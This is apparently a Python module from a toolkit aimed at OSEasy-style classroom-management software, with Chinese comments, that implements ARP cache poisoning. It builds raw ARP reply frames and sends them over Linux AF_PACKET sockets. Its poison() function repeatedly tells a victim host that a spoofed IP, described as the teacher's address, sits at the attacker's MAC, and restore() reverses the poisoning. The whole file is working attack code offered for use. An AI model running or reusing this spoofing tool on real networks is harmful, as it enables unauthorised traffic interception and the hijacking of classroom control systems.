# -*- coding: utf-8 -*-
"""ARP 层：把本机放到学生配置的教师 IP 上，以及 netns 实验入口。"""
from __future__ import annotations

import os
import socket
import struct
import time

from oseasy_toolkit.features.discovery import arp_lab


def mac_bytes(mac):
    return bytes.fromhex(mac.replace(":", "").replace("-", ""))


def build_arp(eth_dst, eth_src, sha, spa, tha, tpa):
    eth = eth_dst + eth_src + bytearray([8, 6])
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
    arp += sha + socket.inet_aton(spa) + tha + socket.inet_aton(tpa)
    return eth + arp


def send_l2(iface, frame):
    if not hasattr(socket, "AF_PACKET"):
        raise RuntimeError("ARP 原始帧仅支持 Linux（AF_PACKET）")
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    try:
        sock.bind((iface, 0))
        sock.send(frame)
    finally:
        sock.close()


def iface_mac(iface):
    path = "/sys/class/net/%s/address" % iface
    try:
        return open(path).read().strip().upper()
    except OSError:
        raise RuntimeError("无法读取 %s 的 MAC（需要 Linux sysfs）" % iface)


def poison(iface, victim_ip, victim_mac, spoof_ip, attacker_mac=None,
           interval=None, count=0, dry_run=False, on_log=None):
    """周期性告诉 victim：spoof_ip 在本机 MAC 上。count=0 表示直到 Ctrl-C。"""
    log = on_log or (lambda text, tag="info": None)
    if interval is None:
        try:
            from oseasy_toolkit.features.preferences import timing
            interval = timing.get("arp.send_s")
        except Exception:            # noqa: BLE001
            interval = 2.0
    if attacker_mac is None:
        attacker_mac = iface_mac(iface)
    frame = build_arp(mac_bytes(victim_mac), mac_bytes(attacker_mac),
                      mac_bytes(attacker_mac), spoof_ip,
                      mac_bytes(victim_mac), victim_ip)
    log("poison: %s <- %s is-at %s" % (victim_ip, spoof_ip, attacker_mac), "warn")
    if dry_run:
        return frame
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        raise RuntimeError("ARP 投毒需要 root")
    sent = 0
    while True:
        send_l2(iface, frame)
        sent += 1
        if count and sent >= count:
            break
        time.sleep(interval)
    return sent


def restore(iface, victim_ip, victim_mac, spoof_ip, real_mac,
            attacker_mac=None, count=3, on_log=None):
    """恢复正确映射。"""
    log = on_log or (lambda text, tag="info": None)
    if attacker_mac is None:
        attacker_mac = iface_mac(iface)
    frame = build_arp(mac_bytes(victim_mac), mac_bytes(attacker_mac),
                      mac_bytes(real_mac), spoof_ip,
                      mac_bytes(victim_mac), victim_ip)
    for _ in range(count):
        send_l2(iface, frame)
        time.sleep(0.5)
    log("restore: %s is-at %s" % (spoof_ip, real_mac), "done")
    return count


def run_lab(out_path="/tmp/arp_lab.json", keep=False):
    return arp_lab.run(out_path=out_path, keep=keep)
